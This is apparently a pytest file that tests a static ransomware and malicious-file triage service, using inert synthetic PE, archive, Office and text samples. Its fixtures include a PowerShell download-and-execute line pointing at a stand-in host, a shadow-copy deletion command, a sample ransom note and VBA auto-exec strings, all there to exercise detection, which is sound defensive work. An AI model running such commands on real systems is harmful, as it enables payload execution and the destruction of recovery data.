"""Static file triage tests.

All samples are synthetic and built in memory: a structurally valid but inert PE (no
code is ever run: sections hold zero bytes or random filler), ZIP/OOXML packages built
with ``zipfile``, and short text files. Nothing here is malware.
"""
import io
import json
import os
import pathlib
import struct
import time
import zipfile

import pytest

from backend.services.file_triage import yara_scan
from backend.services.file_triage.common import shannon_entropy, window_entropies
from backend.services.file_triage.pe import api_base_name, assess_import_profile, categorize_imports
from backend.services.file_triage.signatures import identify
from backend.services.file_triage.strings_scan import find_wallets, valid_base58check, valid_bech32
from backend.services.ransomware_service import analyze_file_static

try:
    import yara  # noqa: F401
    HAS_YARA = True
except Exception:  # noqa: BLE001
    HAS_YARA = False


# ── Helpers ────────────────────────────────────────────────────────────────────
def _align(value: int, alignment: int) -> int:
    return (value + alignment - 1) // alignment * alignment


def _build_idata(imports: dict[str, list[str]], base_rva: int) -> tuple[bytes, int]:
    """Import descriptors + ILT/IAT + hint/name entries for a PE32 import directory."""
    dlls = list(imports.items())
    desc_size = 20 * (len(dlls) + 1)
    offset, ilt, iat = desc_size, [], []
    for _, funcs in dlls:
        ilt.append(offset)
        offset += 4 * (len(funcs) + 1)
    for _, funcs in dlls:
        iat.append(offset)
        offset += 4 * (len(funcs) + 1)
    blob = bytearray(offset)
    for index, (dll, funcs) in enumerate(dlls):
        name_off = len(blob)
        blob += dll.encode() + b"\x00" + (b"\x00" if len(dll) % 2 == 0 else b"")
        for slot, func in enumerate(funcs):
            hint_off = len(blob)
            blob += struct.pack("<H", 0) + func.encode() + b"\x00"
            if len(blob) % 2:
                blob += b"\x00"
            for table in (ilt[index], iat[index]):
                struct.pack_into("<I", blob, table + 4 * slot, base_rva + hint_off)
        struct.pack_into("<IIIII", blob, 20 * index, base_rva + ilt[index], 0, 0, base_rva + name_off, base_rva + iat[index])
    return bytes(blob), desc_size


def build_pe(imports=None, sections=None, timestamp=1_600_000_000, dll=False, security_blob=b""):
    """Build a minimal, inert PE32 file in memory. Sections: [(name, data, characteristics)]."""
    sections = list(sections or [(b".text", b"\x00" * 16, 0x60000020)])
    file_align, sect_align = 0x200, 0x1000
    import_dir = (0, 0)
    if imports:
        rva = sect_align * (len(sections) + 1)
        idata, desc_size = _build_idata(imports, rva)
        sections.append((b".idata", idata, 0xC0000040))
        import_dir = (rva, desc_size)
    assert len(sections) <= 5, "headers sized for at most 5 sections"
    body, headers, raw_ptr = b"", [], 0x200
    for index, (name, data, chars) in enumerate(sections):
        raw_size = _align(len(data), file_align)
        rva = sect_align * (index + 1)
        headers.append(struct.pack("<8sIIIIIIHHI", name.ljust(8, b"\x00"), len(data), rva, raw_size, raw_ptr,
                                   0, 0, 0, 0, chars))
        body += data.ljust(raw_size, b"\x00")
        raw_ptr += raw_size
    size_of_image = sect_align * (len(sections) + 1)
    security_dir = (0, 0)
    if security_blob:
        security_dir = (_align(0x200 + len(body), 8), len(security_blob))
    data_dirs = [(0, 0)] * 16
    data_dirs[1], data_dirs[4] = import_dir, security_dir
    optional = struct.pack("<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII", 0x10B, 14, 0, 0x200, 0x200, 0, 0x1000, 0x1000, 0x2000,
                           0x400000, sect_align, file_align, 6, 0, 0, 0, 6, 0, 0, size_of_image, 0x200, 0, 2, 0,
                           0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    optional += b"".join(struct.pack("<II", *entry) for entry in data_dirs)
    coff = struct.pack("<HHIIIHH", 0x14C, len(sections), timestamp, 0, 0, len(optional), 0x0102 | (0x2000 if dll else 0))
    dos = b"MZ" + b"\x00" * 0x3A + struct.pack("<I", 0x40)
    head = (dos + b"PE\x00\x00" + coff + optional + b"".join(headers)).ljust(0x200, b"\x00")
    pe = head + body
    if security_blob:
        pe = pe.ljust(security_dir[0], b"\x00") + security_blob
    return pe


RANSOM_IMPORTS = {
    "kernel32.dll": ["FindFirstFileW", "FindNextFileW", "WriteFile", "MoveFileExW", "GetLogicalDrives"],
    "advapi32.dll": ["CryptAcquireContextW", "CryptGenKey", "CryptEncrypt"],
}


def build_zip(entries, encrypted=()):
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, payload in entries:
            archive.writestr(name, payload)
    data = bytearray(buffer.getvalue())
    for name in encrypted:
        _mark_encrypted(data, name.encode())
    return bytes(data)


def _mark_encrypted(data: bytearray, name: bytes) -> None:
    """Set the 'encrypted' general-purpose flag for one entry (metadata only, for the test)."""
    pos = data.find(b"PK\x01\x02")
    while pos >= 0:
        name_len = struct.unpack_from("<H", data, pos + 28)[0]
        if data[pos + 46:pos + 46 + name_len] == name:
            data[pos + 8] |= 0x01
            local = struct.unpack_from("<I", data, pos + 42)[0]
            data[local + 6] |= 0x01
            return
        pos = data.find(b"PK\x01\x02", pos + 4)
    raise AssertionError(f"entry {name!r} not found")


def finding_ids(result):
    return {item["id"] for item in result["findings"]}


def check_status(result, check_id):
    return next(row["status"] for row in result["checks"] if row["id"] == check_id)


def assert_contract(result):
    json.dumps(result)  # every result must be JSON-serializable
    for key in ("is_ransomware", "risk_level", "ransomware_family", "findings", "checks", "explanation",
                "analysis_scope", "file", "limitations", "ai", "analysis_status"):
        assert key in result, key
    assert result["analysis_scope"] == "static_file_triage_only"
    assert set(result["file"]) >= {"filename", "size_bytes", "md5", "sha1", "sha256", "detected_type", "mime_guess",
                                   "extension", "entropy_bits_per_byte"}
    assert result["ai"]["used"] is False
    assert any("never executed" in item for item in result["limitations"])


# ── Import categorization (synthetic import lists) ─────────────────────────────
def test_api_base_name_strips_ansi_unicode_suffix():
    assert api_base_name("CryptAcquireContextW") == "CryptAcquireContext"
    assert api_base_name("FindFirstFileExA") == "FindFirstFileEx"
    assert api_base_name("WriteFile") == "WriteFile"
    assert api_base_name("CreateRemoteThreadEx") == "CreateRemoteThreadEx"


def test_categorize_imports_groups_capabilities():
    categories = categorize_imports(["CryptEncrypt", "BCryptGenerateSymmetricKey", "FindFirstFileExW", "MoveFileExW",
                                     "SetFileAttributesW", "VirtualAllocEx", "WriteProcessMemory", "IsDebuggerPresent",
                                     "OpenSCManagerW", "InternetOpenUrlA", "GetProcAddress"])
    assert categories["crypto"] == ["BCryptGenerateSymmetricKey", "CryptEncrypt"]
    assert categories["file_enumeration"] == ["FindFirstFileExW"]
    assert set(categories["file_modification"]) == {"MoveFileExW", "SetFileAttributesW"}
    assert set(categories["process_injection"]) == {"VirtualAllocEx", "WriteProcessMemory"}
    assert categories["anti_analysis"] == ["IsDebuggerPresent"]
    assert categories["service_and_recovery"] == ["OpenSCManagerW"]
    assert categories["networking"] == ["InternetOpenUrlA"]
    assert all("GetProcAddress" not in names for names in categories.values())


def test_import_profile_requires_real_encryption_api():
    full = assess_import_profile(categorize_imports(["CryptEncrypt", "FindFirstFileW", "WriteFile"]))
    assert [item["id"] for item in full] == ["pe_ransomware_capable_imports"]
    assert full[0]["severity"] == "medium" and "not proof" in full[0]["detail"]
    # Randomness/context acquisition alone is not an encryption capability.
    weak = assess_import_profile(categorize_imports(["CryptAcquireContextW", "FindFirstFileW", "WriteFile"]))
    assert weak == []


def test_import_categories_ignore_lookalikes_and_deduplicate():
    names = [f"CryptEncrypt{i}" for i in range(10)] + ["CryptEncrypt"] * 200
    assert categorize_imports(names)["crypto"] == ["CryptEncrypt"]


# ── PE path ────────────────────────────────────────────────────────────────────
def test_minimal_pe_with_imports_is_parsed():
    result = analyze_file_static(build_pe(imports=RANSOM_IMPORTS), "tool.exe")
    assert_contract(result)
    pe = result["pe"]
    assert result["file"]["detected_type"] == "Windows PE executable (EXE)"
    assert pe["machine"] == "I386" and pe["subsystem"] == "WINDOWS_GUI" and pe["is_dll"] is False
    assert pe["imports"]["function_count"] == 8 and pe["imports"]["dll_count"] == 2
    assert pe["imports"]["categories"]["crypto"] == ["CryptAcquireContextW", "CryptEncrypt", "CryptGenKey"]
    assert pe["imphash"] and len(pe["imphash"]) == 32
    assert pe["authenticode"] == {"present": False, "within_file": False, "size_bytes": 0, "validity_checked": False}
    assert "pe_ransomware_capable_imports" in finding_ids(result)
    # A capability profile alone is not ransomware evidence.
    assert result["is_ransomware"] is False
    assert result["risk_level"] == "medium"
    assert check_status(result, "pe_imports") == "flag"
    assert result["analysis_status"] == "completed"


def test_pe_packer_hints_and_future_timestamp():
    random_section = (b"UPX1", os.urandom(4096), 0xE0000020)  # RWX + random filler
    pe_bytes = build_pe(sections=[(b"UPX0", b"\x00" * 16, 0xE0000080), random_section],
                        timestamp=int(time.time()) + 10 * 365 * 86400)
    result = analyze_file_static(pe_bytes, "packed.exe")
    assert_contract(result)
    ids = finding_ids(result)
    assert {"pe_packer_sections", "pe_rwx_sections", "pe_high_entropy_sections", "pe_few_imports",
            "pe_future_timestamp"} <= ids
    assert set(result["pe"]["packer_hints"]) >= {"packer_section_names", "rwx_sections", "high_entropy_sections"}
    assert all(item["severity"] == "low" for item in result["findings"] if item["id"].startswith("pe_"))
    assert result["is_ransomware"] is False


def test_authenticode_presence_is_reported_but_not_validated():
    result = analyze_file_static(build_pe(security_blob=b"\x30\x82" + b"\x00" * 62), "signed.exe")
    assert result["pe"]["authenticode"]["present"] is True
    assert result["pe"]["authenticode"]["validity_checked"] is False
    row = next(row for row in result["checks"] if row["id"] == "pe_signature_presence")
    assert row["status"] == "info" and "NOT verified" in row["detail"]


@pytest.mark.parametrize("sample", [
    b"MZ" + b"\x90" * 100,                                                      # no PE header at all
    b"MZ" + b"\x00" * 0x3A + struct.pack("<I", 0x40) + b"PE\x00\x00" + b"\x01" * 30,  # truncated PE
    build_pe(imports=RANSOM_IMPORTS)[:0x150],                                   # cut inside the headers
])
def test_malformed_pe_reports_error_without_crashing(sample):
    result = analyze_file_static(sample, "broken.exe")
    assert_contract(result)
    assert check_status(result, "pe_structure") == "error"
    assert "pe_malformed" in finding_ids(result)
    assert result["analysis_status"] == "partial"


# ── Filename / signature checks ────────────────────────────────────────────────
def test_extension_mismatch_pe_named_pdf_is_high():
    result = analyze_file_static(build_pe(), "invoice.pdf")
    assert_contract(result)
    mismatch = next(item for item in result["findings"] if item["id"] == "extension_mismatch")
    assert mismatch["severity"] == "high"
    assert check_status(result, "extension_signature") == "flag"
    assert result["risk_level"] == "high"
    assert result["is_ransomware"] is False  # masquerading is suspicious but not ransomware-specific


def test_double_extension_is_high():
    result = analyze_file_static(build_pe(), "invoice.pdf.exe")
    assert_contract(result)
    double = next(item for item in result["findings"] if item["id"] == "double_extension")
    assert double["severity"] == "high"
    assert check_status(result, "extension_signature") == "pass"  # .exe matches the PE content


def test_version_numbers_are_not_double_extensions():
    result = analyze_file_static(build_pe(), "setup.v1.2.exe")
    assert "double_extension" not in finding_ids(result)


def test_bidi_override_in_filename_is_flagged():
    result = analyze_file_static(build_pe(), "invoice‮fdp.exe")
    assert "filename_bidi_override" in finding_ids(result)
    json.dumps(result)


def test_script_disguised_as_pdf():
    script = b"$c = New-Object Net.WebClient\nIEX ($c.DownloadString('http://example.invalid/a'))\nWrite-Host done\n"
    result = analyze_file_static(script, "invoice.pdf")
    assert_contract(result)
    assert result["file"]["detected_type"].startswith("PowerShell")
    mismatch = next(item for item in result["findings"] if item["id"] == "extension_mismatch")
    assert mismatch["severity"] == "medium"
    assert "strings_suspicious_powershell" in finding_ids(result)


@pytest.mark.parametrize("data,key", [
    (b"\x7fELF\x02\x01\x01" + b"\x00" * 64, "elf"),
    (b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n", "pdf"),
    (b"{\\rtf1\\ansi hello}", "rtf"),
    (b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68, "lnk"),
    (b"\x00" * 0x8001 + b"CD001" + b"\x00" * 10, "iso"),
    (b"7z\xbc\xaf\x27\x1c\x00\x04", "7z"),
    (b"Rar!\x1a\x07\x01\x00", "rar"),
    (b"\x1f\x8b\x08\x00" + b"\x00" * 16, "gzip"),
    (b"\x89PNG\r\n\x1a\n" + b"\x00" * 16, "png"),
    (b"\xff\xd8\xff\xe0" + b"\x00" * 16, "jpeg"),
    (b"GIF89a" + b"\x00" * 16, "gif"),
    (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64, "ole"),
    (b"\xcf\xfa\xed\xfe" + b"\x00" * 28, "macho"),
    (b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + b"\x00" * 16, "java_class"),
    (b"#!/bin/bash\necho hi\n", "script_shell"),
    (b"@echo off\r\nset X=1\r\ngoto :end\r\n", "script_batch"),
    (b"Dim s\r\nSet s = CreateObject(\"WScript.Shell\")\r\n", "script_vbscript"),
    (b"just some notes about lunch\n", "text"),
    (os.urandom(256).replace(b"MZ", b"zz"), "data"),
])
def test_signature_identification(data, key):
    if key == "data" and identify(data).key != "data":
        pytest.skip("random sample happened to start with a known magic value")
    assert identify(data).key == key


# ── Entropy ────────────────────────────────────────────────────────────────────
def test_entropy_math():
    assert shannon_entropy(b"") == 0.0
    assert shannon_entropy(b"aaaa") == 0.0
    assert shannon_entropy(bytes(range(256)) * 4) == pytest.approx(8.0)
    assert len(window_entropies(os.urandom(8192 * 3))) == 3


def test_random_bytes_are_flagged_but_not_called_ransomware():
    result = analyze_file_static(os.urandom(64 * 1024), "blob.dat")
    assert_contract(result)
    assert result["file"]["entropy_bits_per_byte"] > 7.9
    entropy = next(item for item in result["findings"] if item["id"] == "entropy_near_random")
    assert entropy["severity"] == "medium"
    assert result["risk_level"] != "high"
    assert result["is_ransomware"] is False
    assert result["entropy"]["windows_analyzed"] == 8


def test_victim_file_extension_is_reported_as_artifact():
    result = analyze_file_static(os.urandom(4096), "budget.xlsx.locked")
    item = next(item for item in result["findings"] if item["id"] == "ransomware_extension_on_file")
    assert item["severity"] == "medium" and "victim" in item["detail"]
    assert result["is_ransomware"] is False


# ── Archives / Office ──────────────────────────────────────────────────────────
def test_zip_with_exe_and_encrypted_entry():
    data = build_zip([("readme.txt", b"hello"), ("setup.exe", build_pe()), ("secret.docx", b"x" * 100)],
                     encrypted=["secret.docx"])
    result = analyze_file_static(data, "bundle.zip")
    assert_contract(result)
    archive = result["archive"]
    assert archive["entry_count"] == 3 and archive["encrypted_entries"] == 1 and archive["extracted"] is False
    assert archive["executable_or_script_entries"] == ["setup.exe"]
    assert {"archive_executable_members", "archive_encrypted_members"} <= finding_ids(result)
    assert {"name": "setup.exe", "detected": "Windows executable (MZ)"} in archive["sniffed_members"]
    assert check_status(result, "archive") == "flag"


def test_zip_member_double_extension_and_hidden_executable():
    data = build_zip([("invoice.pdf.exe", b"MZ" + b"\x00" * 64), ("notes.txt", build_pe())])
    result = analyze_file_static(data, "docs.zip")
    ids = finding_ids(result)
    assert "archive_double_extension" in ids
    hidden = next(item for item in result["findings"] if item["id"] == "archive_hidden_executable")
    assert hidden["severity"] == "high" and "notes.txt" in hidden["evidence"]


def test_zip_bomb_hint_from_metadata_only():
    data = build_zip([("big.bin", b"\x00" * (12 * 1024 * 1024))])
    result = analyze_file_static(data, "big.zip")
    assert "archive_bomb_hint" in finding_ids(result)
    assert result["archive"]["sniffed_members"] == []  # header sniffing reads only a few bytes


def test_ooxml_with_vba_project_is_flagged():
    entries = [("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w:document/>"),
               ("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 504)]
    result = analyze_file_static(build_zip(entries), "report.docx")
    assert_contract(result)
    assert result["file"]["detected_type"].startswith("Office Open XML word-processing")
    assert result["office"]["vba_project"] is True and result["office"]["vba_part_is_ole"] is True
    macro = next(item for item in result["findings"] if item["id"] == "office_vba_project")
    assert macro["severity"] == "medium"
    assert "office_macro_extension_mismatch" in finding_ids(result)
    assert check_status(result, "office_macros") == "flag"
    # Same package with the macro-enabled extension: no extension mismatch finding.
    docm = analyze_file_static(build_zip(entries), "report.docm")
    assert "office_macro_extension_mismatch" not in finding_ids(docm)
    assert check_status(docm, "extension_signature") == "pass"


def test_ole_document_with_auto_exec_macro_names():
    blob = (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 504 + "_VBA_PROJECT".encode("utf-16-le")
            + b"\x00" * 64 + b"Attribute VB_Name\x00Sub AutoOpen()\x00CreateObject(\"WScript.Shell\")" + b"\x00" * 64)
    result = analyze_file_static(blob, "letter.doc")
    assert_contract(result)
    assert {"office_vba_project", "office_auto_exec", "office_suspicious_vba_keywords"} <= finding_ids(result)
    assert "AutoOpen" in result["office"]["auto_exec_names"]


def test_plain_ole_without_macros_passes():
    result = analyze_file_static(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 1024, "old.doc")
    assert check_status(result, "office_macros") == "pass"


# ── Strings ────────────────────────────────────────────────────────────────────
def test_wallet_validation():
    assert valid_base58check("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa")       # well-known public address
    assert not valid_base58check("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb")   # checksum broken
    assert valid_bech32("bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4")      # BIP-173 test vector
    assert not valid_bech32("bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t5")
    assert find_wallets("pay to 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb now") == []


def test_ransom_note_text_file_is_ransomware():
    note = (b"All your files have been encrypted!\r\nTo decrypt your files send 0.1 bitcoin to "
            b"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa and contact us at abcdefghijklmnop.onion\r\n"
            b"Do not rename encrypted files.\r\n")
    result = analyze_file_static(note, "README_RESTORE.txt")
    assert_contract(result)
    ids = finding_ids(result)
    assert {"strings_ransom_note", "strings_crypto_wallet", "strings_tor_contact"} <= ids
    assert result["is_ransomware"] is True and result["risk_level"] == "high"
    assert result["ransomware_family"] == "unknown"


def test_shadow_deletion_in_pe_with_crypto_imports_is_ransomware():
    command = (b".data", b"cmd.exe /c vssadmin.exe delete shadows /all /quiet\x00", 0xC0000040)
    pe_bytes = build_pe(imports=RANSOM_IMPORTS, sections=[(b".text", b"\x00" * 16, 0x60000020), command])
    result = analyze_file_static(pe_bytes, "svc.exe")
    assert_contract(result)
    assert {"strings_recovery_inhibition", "pe_ransomware_capable_imports"} <= finding_ids(result)
    assert result["is_ransomware"] is True
    assert any("recovery-inhibition" in reason for reason in result["ransomware_evidence"])


def test_embedded_urls_counted():
    result = analyze_file_static(b"see https://example.com/a and http://example.org/b for docs\n", "notes.txt")
    assert result["strings"]["url_count"] == 2
    assert "strings_urls" in finding_ids(result)


def test_legacy_contract_still_holds():
    result = analyze_file_static(b"benign test bytes", "sample.bin")
    assert len(result["file"]["sha256"]) == 64
    assert result["analysis_scope"] == "static_file_triage_only"
    assert result["is_ransomware"] is False and result["risk_level"] == "low"
    assert_contract(result)


# ── YARA ───────────────────────────────────────────────────────────────────────
@pytest.mark.skipif(not HAS_YARA, reason="yara-python not installed")
def test_yara_matches_crafted_benign_text():
    text = (b"Training example for analysts.\nYour files have been encrypted.\n"
            b"To decrypt your files you would need a decryption key.\n")
    result = analyze_file_static(text, "training.txt")
    assert_contract(result)
    assert result["yara"]["performed"] is True
    rules = [row["rule"] for row in result["yara"]["matches"]]
    assert "CRA_Ransom_Note_Phrases" in rules
    item = next(f for f in result["findings"] if f["source"] == "yara")
    assert item["severity"] == "high" and "$enc1" in item["evidence"]
    assert check_status(result, "yara") == "flag"


@pytest.mark.skipif(not HAS_YARA, reason="yara-python not installed")
def test_yara_family_comes_from_rule_meta():
    result = analyze_file_static(b"WANACRY!" + os.urandom(2048), "photo.jpg.WNCRY")
    assert result["ransomware_family"] == "WannaCry"
    assert result["is_ransomware"] is False  # victim-file header rule is medium severity
    json.dumps(result)


@pytest.mark.skipif(not HAS_YARA, reason="yara-python not installed")
def test_bundled_rules_compile_without_warnings():
    import yara as yara_module
    for path in yara_scan.rule_files(pathlib.Path(__file__).resolve().parent.parent / "backend" / "yara_rules"):
        yara_module.compile(filepath=str(path), error_on_warning=True)
        text = path.read_text()
        assert text.count("author = \"Cyber Resilience Authority\"") == text.count("\nrule ")


def test_yara_not_installed_reports_not_performed(monkeypatch):
    monkeypatch.setattr(yara_scan, "yara", None)
    result = analyze_file_static(b"Your files have been encrypted. To decrypt your files pay.", "a.txt")
    row = next(row for row in result["checks"] if row["id"] == "yara")
    assert row["status"] == "not_performed" and "not installed" in row["detail"]
    assert result["yara"]["performed"] is False
    json.dumps(result)


def test_yara_without_rules_reports_not_performed(tmp_path):
    section = yara_scan.scan_yara(b"anything", tmp_path)
    assert section.checks[0]["status"] == "not_performed"
    missing = yara_scan.scan_yara(b"anything", tmp_path / "missing")
    assert missing.checks[0]["status"] == "not_performed"


@pytest.mark.skipif(not HAS_YARA, reason="yara-python not installed")
def test_yara_broken_rule_reports_error(tmp_path):
    (tmp_path / "bad.yar").write_text("rule broken { condition: }")
    section = yara_scan.scan_yara(b"anything", tmp_path)
    assert section.checks[0]["status"] == "error"


def test_backup_product_wording_is_not_a_ransom_note():
    text = b"With SecureSync, your files are encrypted and synced to the cloud automatically.\n" * 3
    result = analyze_file_static(text, "readme.txt")
    assert "strings_ransom_note" not in finding_ids(result)
    assert result["is_ransomware"] is False
    assert any("describe ransomware" in item for item in result["limitations"])


def test_empty_file_does_not_crash():
    result = analyze_file_static(b"", "empty.txt")
    assert_contract(result)
    assert result["file"]["size_bytes"] == 0
